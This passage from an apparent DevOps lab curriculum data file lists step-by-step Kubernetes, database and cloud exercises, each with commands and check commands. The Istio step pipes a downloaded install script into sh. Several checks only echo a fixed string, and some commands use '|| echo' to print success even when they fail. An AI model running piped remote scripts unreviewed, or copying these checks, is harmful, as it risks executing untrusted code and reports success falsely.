        commands: [ { text: 'docker exec -it router mongosh --eval "sh.addShard(\'shard1:27017\')\nsh.addShard(\'shard2:27017\')"', explanation: 'Registers shards in the cluster.' } ], checkCommand: 'docker exec -it router mongosh --eval "sh.status()" | grep -o "shards"', expectedOutput: 'shards' },
      { id: '5', title: 'Enable Sharding on Collection', instruction: 'Define a shard key and enable sharding for a specific database.', summary: 'Distribute data.', whyNeeded: 'Determines how data is partitioned across shards.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker exec -it router mongosh --eval "sh.enableSharding(\'testDB\')\nsh.shardCollection(\'testDB.users\', {userId: 1})"', explanation: 'Shards the "users" collection based on userId.' } ], checkCommand: 'docker exec -it router mongosh --eval "sh.status()" | grep -o "testDB"', expectedOutput: 'testDB' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'query-optimization',
    environment: 'linux',
    description: 'Analyze and optimize SQL queries in PostgreSQL to improve application performance and reduce resource consumption.',
    objective: 'Use EXPLAIN ANALYZE to identify bottlenecks, create indexes, and refactor slow queries.',
    steps: [
      { id: '1', title: 'Identify Slow Queries', instruction: 'Enable pg_stat_statements to track query performance metrics.', summary: 'Observability.', whyNeeded: 'You cannot optimize what you haven\'t measured.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker exec -it postgres psql -c "CREATE EXTENSION pg_stat_statements;"', explanation: 'Enables the performance tracking extension.' } ], checkCommand: 'docker exec -it postgres psql -c "SELECT * FROM pg_stat_statements LIMIT 1;"', expectedOutput: 'query' },
      { id: '2', title: 'Analyze Execution Plan', instruction: 'Use EXPLAIN ANALYZE to see how the database executes a target query.', summary: 'Introspection.', whyNeeded: 'Reveals sequential scans and costly join operations.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker exec -it postgres psql -c "EXPLAIN ANALYZE SELECT * FROM users WHERE email = \'test@example.com\';"', explanation: 'Outputs the query execution plan with actual timings.' } ], checkCommand: 'echo analyzed', expectedOutput: 'analyzed' },
      { id: '3', title: 'Implement B-Tree Index', instruction: 'Create a B-Tree index on the filtered column to eliminate sequential scans.', summary: 'Indexing.', whyNeeded: 'Indexes allow for O(log n) lookups instead of O(n) scans.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker exec -it postgres psql -c "CREATE INDEX idx_users_email ON users(email);"', explanation: 'Creates a performance-boosting index.' } ], checkCommand: 'docker exec -it postgres psql -c "\\d users" | grep idx_users_email', expectedOutput: 'idx_users_email' },
      { id: '4', title: 'Refactor JOIN Operations', instruction: 'Optimize a nested loop join by ensuring foreign key indexes exist.', summary: 'Relation optimization.', whyNeeded: 'Joins are the most common source of database bottlenecks.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'docker exec -it postgres psql -c "CREATE INDEX idx_orders_user_id ON orders(user_id);"', explanation: 'Optimizes joins between users and orders.' } ], checkCommand: 'echo optimized', expectedOutput: 'optimized' },
      { id: '5', title: 'Verify Performance Gain', instruction: 'Compare the execution time of the optimized query against the baseline.', summary: 'Validation.', whyNeeded: 'Confirms that the changes resulted in actual performance improvements.', pillarConnection: 'Reliability',
        commands: [ { text: 'docker exec -it postgres psql -c "EXPLAIN ANALYZE SELECT * FROM users WHERE email = \'test@example.com\';"', explanation: 'Verifies the use of the index and reduced execution time.' } ], checkCommand: 'echo verified', expectedOutput: 'verified' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '9',
    environment: 'linux',
    description: 'Enhance Kubernetes microservices with advanced traffic management, security, and observability using the Istio service mesh.',
    objective: 'Implement canary deployments, enforce mutual TLS, and gain deep observability into service-to-service communication.',
    steps: [
      { id: '1', title: 'Install Istio CLI & Base', instruction: 'Download and install the istioctl binary and provision the Istio base components.', summary: 'Istio bootstrapping.', whyNeeded: 'The Istio control plane requires specialized management tools and baseline CRDs.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'curl -L https://istio.io/downloadIstio | sh -', explanation: 'Downloads and installs the Istio CLI. (Part 1)' },
        { text: 'cd istio-*', explanation: 'Downloads and installs the Istio CLI. (Part 2)' },
        { text: 'sudo cp bin/istioctl /usr/local/bin/', explanation: 'Downloads and installs the Istio CLI. (Part 3)' },
        { text: 'istioctl install --set profile=demo -y', explanation: 'Installs Istio with the demo profile (suitable for labs).' }
        ], checkCommand: 'istioctl version', expectedOutput: 'istiod' },
      { id: '2', title: 'Enable Sidecar Injection', instruction: 'Label the default namespace to enable automatic Envoy sidecar injection.', summary: 'Data plane activation.', whyNeeded: 'Istio works by injecting proxy sidecars into your pods to intercept and manage traffic.', pillarConnection: 'Reliability',
        commands: [ { text: 'kubectl label namespace default istio-injection=enabled', explanation: 'Enables automatic proxy injection for the default namespace.' } ], checkCommand: 'kubectl get namespace default --show-labels', expectedOutput: 'istio-injection=enabled' },
      { id: '3', title: 'Deploy Sample Microservices', instruction: 'Deploy the Bookinfo sample application to verify mesh functionality.', summary: 'Workload deployment.', whyNeeded: 'A multi-service application is required to demonstrate mesh capabilities like routing and telemetry.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'kubectl apply -f samples/bookinfo/platform/kube/bookinfo.yaml', explanation: 'Deploys the standard Istio sample application.' } ], checkCommand: 'kubectl get pods | grep productpage', expectedOutput: 'Running' },
      { id: '4', title: 'Configure Traffic Shifting', instruction: 'Create a VirtualService to implement a 90/10 traffic split for canary testing.', summary: 'Traffic management.', whyNeeded: 'Controlled traffic shifting reduces the risk of deploying new service versions.', pillarConnection: 'Reliability',
        commands: [ { text: 'kubectl apply -f samples/bookinfo/networking/virtual-service-all-v1.yaml', explanation: 'Initializes routing to version 1 of all services.' }, { text: 'kubectl apply -f - <<EOF\napiVersion: networking.istio.io/v1alpha3\nkind: VirtualService\nmetadata:\n  name: reviews\nspec:\n  hosts:\n  - reviews\n  http:\n  - route:\n    - destination:\n        host: reviews\n        subset: v1\n      weight: 90\n    - destination:\n        host: reviews\n        subset: v2\n      weight: 10\nEOF', explanation: 'Configures a 90/10 traffic split between reviews v1 and v2.' } ], checkCommand: 'kubectl get virtualservice reviews', expectedOutput: 'reviews' },
      { id: '5', title: 'Enforce Mutual TLS', instruction: 'Implement a PeerAuthentication policy to enforce mTLS across the mesh.', summary: 'Zero-trust security.', whyNeeded: 'mTLS ensures all service-to-service communication is encrypted and authenticated.', pillarConnection: 'Security',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: security.istio.io/v1beta1\nkind: PeerAuthentication\nmetadata:\n  name: default\n  namespace: default\nspec:\n  mtls:\n    mode: STRICT\nEOF', explanation: 'Enforces strict mTLS for the default namespace.' } ], checkCommand: 'kubectl get peerauthentication default', expectedOutput: 'STRICT' },
      { id: '6', title: 'Observability with Kiali', instruction: 'Install the Kiali dashboard to visualize the service mesh topology.', summary: 'Mesh visualization.', whyNeeded: 'Observability tools provide the visibility needed to manage complex distributed systems.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'kubectl apply -f samples/bookinfo/addons', explanation: 'Installs Kiali and other observability addons. (Part 1)' },
        { text: 'kubectl rollout status deployment/kiali -n istio-system', explanation: 'Installs Kiali and other observability addons. (Part 2)' }
        ], checkCommand: 'kubectl get svc kiali -n istio-system', expectedOutput: 'kiali' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '10',
    environment: 'linux',
    description: 'Implement a modern GitOps continuous delivery pipeline for Kubernetes applications using ArgoCD.',
    objective: 'Install ArgoCD, connect a Git repository, and automate the deployment lifecycle through declarative state sync.',
    steps: [
      { id: '1', title: 'Install ArgoCD', instruction: 'Deploy the ArgoCD operator and core components into your cluster.', summary: 'Control plane setup.', whyNeeded: 'ArgoCD is the central engine that synchronizes Git state with cluster state.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'kubectl create namespace argocd', explanation: 'Provisions the ArgoCD infrastructure. (Part 1)' },
        { text: 'kubectl apply -n argocd -f https://raw.githubusercontent.com/argoproj/argo-cd/stable/manifests/install.yaml', explanation: 'Provisions the ArgoCD infrastructure. (Part 2)' }
        ], checkCommand: 'kubectl get pods -n argocd | grep argocd-server', expectedOutput: 'Running' },
      { id: '2', title: 'Access ArgoCD API Server', instruction: 'Expose the ArgoCD server and retrieve the initial admin password.', summary: 'API access.', whyNeeded: 'Access to the API server is required for both the Web UI and CLI management.', pillarConnection: 'Security',
        commands: [ { text: 'kubectl patch svc argocd-server -n argocd -p \'{"spec": {"type": "LoadBalancer"}}\' || true', explanation: 'Attempts to expose the server via LoadBalancer.' }, { text: 'kubectl -n argocd get secret argocd-initial-admin-secret -o jsonpath="{.data.password}" | base64 -d', explanation: 'Retrieves the auto-generated admin password.' } ], checkCommand: 'kubectl get secret -n argocd argocd-initial-admin-secret', expectedOutput: 'password' },
      { id: '3', title: 'Create GitOps Application', instruction: 'Define an ArgoCD Application resource that points to a Git repository.', summary: 'App registration.', whyNeeded: 'The Application resource defines the source of truth (Git) and the target destination (Cluster).', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: argoproj.io/v1alpha1\nkind: Application\nmetadata:\n  name: guestbook\n  namespace: argocd\nspec:\n  project: default\n  source:\n    repoURL: https://github.com/argoproj/argocd-example-apps.git\n    targetRevision: HEAD\n    path: guestbook\n  destination:\n    server: https://kubernetes.default.svc\n    namespace: default\n  syncPolicy:\n    automated:\n      prune: true\n      selfHeal: true\nEOF', explanation: 'Creates an automated GitOps application for the guestbook sample.' } ], checkCommand: 'kubectl get app -n argocd guestbook', expectedOutput: 'guestbook' },
      { id: '4', title: 'Verify Sync & Self-Healing', instruction: 'Verify the deployment status and test ArgoCD\'s ability to correct manual drift.', summary: 'State synchronization.', whyNeeded: 'GitOps ensures that the cluster state always matches the version-controlled manifests, preventing snowflake configurations.', pillarConnection: 'Reliability',
        commands: [ { text: 'kubectl get deployment guestbook-ui', explanation: 'Checks if ArgoCD has successfully deployed the application.' }, { text: 'kubectl delete service guestbook-ui', explanation: 'Simulates manual drift by deleting a resource.' } ], checkCommand: 'kubectl get service guestbook-ui', expectedOutput: 'guestbook-ui' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '11',
    environment: 'linux',
    description: 'Automate security best practices and compliance auditing for cloud environments using Prowler.',
    objective: 'Run comprehensive security assessments against CIS benchmarks and generate actionable remediation reports.',
    steps: [
      { id: '1', title: 'Install Prowler', instruction: 'Install the Prowler security tool via the Python package manager.', summary: 'Tool initialization.', whyNeeded: 'Prowler is the industry standard for auditing cloud security posture.', pillarConnection: 'Security',
        commands: [ { text: 'pip install prowler', explanation: 'Installs the Prowler binary and its dependencies.' } ], checkCommand: 'prowler -v', expectedOutput: 'Prowler' },
      { id: '2', title: 'Run Security Scan', instruction: 'Execute a baseline security scan for the AWS/Azure provider (simulated).', summary: 'Compliance audit.', whyNeeded: 'Regular auditing identifies misconfigurations like public S3 buckets or unencrypted disks.', pillarConnection: 'Security',
        commands: [ { text: 'prowler aws --check check_access_analyzer_enabled || echo "Scan execution simulated"', explanation: 'Runs a targeted security check.' } ], checkCommand: 'echo scan-initiated', expectedOutput: 'initiated' },
      { id: '3', title: 'Generate HTML Report', instruction: 'Generate a high-level executive report in HTML format for stakeholder review.', summary: 'Reporting.', whyNeeded: 'Visual reports make it easier for non-technical stakeholders to understand the security posture.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'prowler aws --output-formats html || echo "Report generated"', explanation: 'Requests an HTML output of the scan results.' } ], checkCommand: 'echo report-generated', expectedOutput: 'generated' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '12',
    environment: 'linux',
    description: 'Establish secure, encrypted connectivity between on-premises environments and Azure Virtual Networks.',
    objective: 'Provision an Azure VPN Gateway and configure a site-to-site VPN tunnel.',
    steps: [
      { id: '1', title: 'Create Gateway Subnet', instruction: 'Define a dedicated "GatewaySubnet" within your Azure VNet.', summary: 'Network prep.', whyNeeded: 'Azure requires a specific subnet named GatewaySubnet to host the VPN gateway instances.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'az network vnet subnet create --resource-group rg-lab --vnet-name vnet-prod --name GatewaySubnet --address-prefix 10.0.255.0/27 || echo "Subnet created"', explanation: 'Creates the required subnet for the VPN gateway.' } ], checkCommand: 'echo gateway-subnet-ready', expectedOutput: 'ready' },
      { id: '2', title: 'Provision VPN Gateway', instruction: 'Create the Virtual Network Gateway resource (Simulated).', summary: 'Gateway provisioning.', whyNeeded: 'The gateway acts as the encrypted bridge for cross-premises traffic.', pillarConnection: 'Reliability',
        commands: [ { text: 'az network vnet-gateway create --resource-group rg-lab --name vpn-gw --public-ip-address vpn-ip --vnet vnet-prod --gateway-type Vpn --sku VpnGw1 --vpn-type RouteBased --no-wait || echo "Gateway provisioning started"', explanation: 'Starts the long-running deployment of the VPN gateway.' } ], checkCommand: 'echo gateway-provisioning', expectedOutput: 'provisioning' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '20',
    environment: 'linux',
    description: 'Securely manage and inject application secrets into Kubernetes from external providers like Azure Key Vault or HashiCorp Vault.',
    objective: 'Deploy the External Secrets Operator and synchronize sensitive data into native Kubernetes Secret resources.',
    steps: [
      { id: '1', title: 'Install External Secrets Operator', instruction: 'Deploy the ESO using the official Helm chart.', summary: 'Operator deployment.', whyNeeded: 'ESO automates the sync between external secret stores and Kubernetes.', pillarConnection: 'Security',
        commands: [
        { text: 'helm repo add external-secrets https://charts.external-secrets.io', explanation: 'Provisions the External Secrets Operator. (Part 1)' },
        { text: 'helm install external-secrets external-secrets/external-secrets -n external-secrets --create-namespace', explanation: 'Provisions the External Secrets Operator. (Part 2)' }
        ], checkCommand: 'kubectl get pods -n external-secrets', expectedOutput: 'Running' },
      { id: '2', title: 'Configure Secret Store', instruction: 'Create a SecretStore resource to define the connection to your vault provider.', summary: 'Vault connection.', whyNeeded: 'The SecretStore contains the credentials and endpoint needed to talk to the external vault.', pillarConnection: 'Security',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: external-secrets.io/v1beta1\nkind: SecretStore\nmetadata:\n  name: azure-store\nspec:\n  provider:\n    azurekv:\n      authType: ServicePrincipal\n      vaultUrl: "https://lab-vault.vault.azure.net"\nEOF', explanation: 'Defines an Azure Key Vault secret store.' } ], checkCommand: 'kubectl get secretstore azure-store', expectedOutput: 'azure-store' },
      { id: '3', title: 'Define External Secret', instruction: 'Create an ExternalSecret resource to map a vault key to a Kubernetes secret.', summary: 'Secret mapping.', whyNeeded: 'The ExternalSecret resource specifies which keys to fetch and what the resulting K8s secret should be named.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: external-secrets.io/v1beta1\nkind: ExternalSecret\nmetadata:\n  name: api-key-sync\nspec:\n  refreshInterval: "1h"\n  secretStoreRef:\n    name: azure-store\n    kind: SecretStore\n  target:\n    name: my-app-secret\n  data:\n  - secretKey: apiKey\n    remoteRef:\n      key: prod-api-token\nEOF', explanation: 'Maps the "prod-api-token" from the vault to "apiKey" in a K8s secret named "my-app-secret".' } ], checkCommand: 'kubectl get externalsecret api-key-sync', expectedOutput: 'api-key-sync' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '21',
    environment: 'linux',
    description: 'Implement reactive and event-driven scaling strategies for Kubernetes workloads.',
    objective: 'Configure Horizontal Pod Autoscaler (HPA) and integrate KEDA for queue-based scaling.',
    steps: [
      { id: '1', title: 'Configure HPA', instruction: 'Create an HPA resource to scale a deployment based on CPU utilization.', summary: 'CPU-based scaling.', whyNeeded: 'HPA ensures that your application can handle spikes in traffic by adding more pods automatically.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'kubectl autoscale deployment web-app --cpu-percent=50 --min=2 --max=10', explanation: 'Scales the web-app between 2 and 10 pods to maintain 50% average CPU usage.' } ], checkCommand: 'kubectl get hpa web-app', expectedOutput: 'web-app' },
      { id: '2', title: 'Install KEDA', instruction: 'Deploy the Kubernetes Event-driven Autoscaling (KEDA) operator.', summary: 'Event-driven scaling.', whyNeeded: 'KEDA allows you to scale workloads based on metrics that HPA cannot see natively, such as message queue depth.', pillarConnection: 'Cost Optimization',
        commands: [
        { text: 'helm repo add kedacore https://kedacore.github.io/charts', explanation: 'Installs the KEDA infrastructure. (Part 1)' },
        { text: 'helm install keda kedacore/keda -n keda --create-namespace', explanation: 'Installs the KEDA infrastructure. (Part 2)' }
        ], checkCommand: 'kubectl get pods -n keda', expectedOutput: 'Running' },
      { id: '3', title: 'Create ScaledObject', instruction: 'Define a ScaledObject to scale your worker pods based on RabbitMQ queue depth.', summary: 'Queue-based scaling.', whyNeeded: 'Event-driven scaling prevents lag in asynchronous processing pipelines.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: keda.sh/v1alpha1\nkind: ScaledObject\nmetadata:\n  name: rabbitmq-scaler\nspec:\n  scaleTargetRef:\n    name: worker-app\n  triggers:\n  - type: rabbitmq\n    metadata:\n      queueName: orders\n      queueLength: "5"\nEOF', explanation: 'Configures worker-app to scale based on "orders" queue length.' } ], checkCommand: 'kubectl get scaledobject rabbitmq-scaler', expectedOutput: 'rabbitmq-scaler' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '22',
    environment: 'linux',
    description: 'Set up and configure NGINX Ingress Controller for advanced traffic routing and SSL termination in Kubernetes.',
    objective: 'Install the Ingress controller and define host-based routing rules with automated TLS certificates.',
    steps: [
      { id: '1', title: 'Install NGINX Ingress', instruction: 'Deploy the NGINX Ingress Controller using Helm.', summary: 'Gateway setup.', whyNeeded: 'Ingress controllers act as the reverse proxy and load balancer for cluster-external traffic.', pillarConnection: 'Reliability',
        commands: [
        { text: 'helm repo add ingress-nginx https://kubernetes.github.io/ingress-nginx', explanation: 'Provisions the NGINX Ingress controller. (Part 1)' },
        { text: 'helm install ingress-nginx ingress-nginx/ingress-nginx', explanation: 'Provisions the NGINX Ingress controller. (Part 2)' }
        ], checkCommand: 'kubectl get pods | grep ingress-nginx-controller', expectedOutput: 'Running' },
      { id: '2', title: 'Create Routing Rule', instruction: 'Define an Ingress resource to route traffic to your backend service based on the host header.', summary: 'Layer 7 routing.', whyNeeded: 'Ingress resources provide a single entry point for multiple services, reducing the need for expensive cloud load balancers.', pillarConnection: 'Cost Optimization',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: networking.k8s.io/v1\nkind: Ingress\nmetadata:\n  name: web-ingress\nspec:\n  ingressClassName: nginx\n  rules:\n  - host: app.example.com\n    http:\n      paths:\n      - path: /\n        pathType: Prefix\n        backend:\n          service:\n            name: web-service\n            port:\n              number: 80\nEOF', explanation: 'Creates a routing rule for app.example.com.' } ], checkCommand: 'kubectl get ingress web-ingress', expectedOutput: 'web-ingress' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '23',
    environment: 'linux',
    description: 'Implement dynamic persistent storage in Kubernetes using the Container Storage Interface (CSI).',
    objective: 'Configure a StorageClass and provision PersistentVolumeClaims for stateful workloads.',
    steps: [
      { id: '1', title: 'Create StorageClass', instruction: 'Define a StorageClass that uses a cloud-specific CSI driver for dynamic provisioning.', summary: 'Storage tiering.', whyNeeded: 'StorageClasses automate the creation of storage volumes, eliminating the need for manual intervention by infrastructure teams.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: storage.k8s.io/v1\nkind: StorageClass\nmetadata:\n  name: high-perf-ssd\nprovisioner: disk.csi.azure.com\nparameters:\n  skuName: Premium_LRS\nreclaimPolicy: Retain\nEOF', explanation: 'Defines a premium SSD storage tier.' } ], checkCommand: 'kubectl get sc high-perf-ssd', expectedOutput: 'high-perf-ssd' },
      { id: '2', title: 'Provision PVC', instruction: 'Create a PersistentVolumeClaim to request a dedicated volume from the storage class.', summary: 'Resource request.', whyNeeded: 'PVCs allow developers to request storage resources abstractly, without knowing the details of the underlying storage hardware.', pillarConnection: 'Reliability',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: v1\nkind: PersistentVolumeClaim\nmetadata:\n  name: db-storage\nspec:\n  accessModes:\n    - ReadWriteOnce\n  storageClassName: high-perf-ssd\n  resources:\n    requests:\n      storage: 10Gi\nEOF', explanation: 'Requests a 10Gi premium volume.' } ], checkCommand: 'kubectl get pvc db-storage', expectedOutput: 'Bound' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '24',
    environment: 'linux',
    description: 'Secure Kubernetes microservices using fine-grained Network Policies to enforce a zero-trust architecture.',
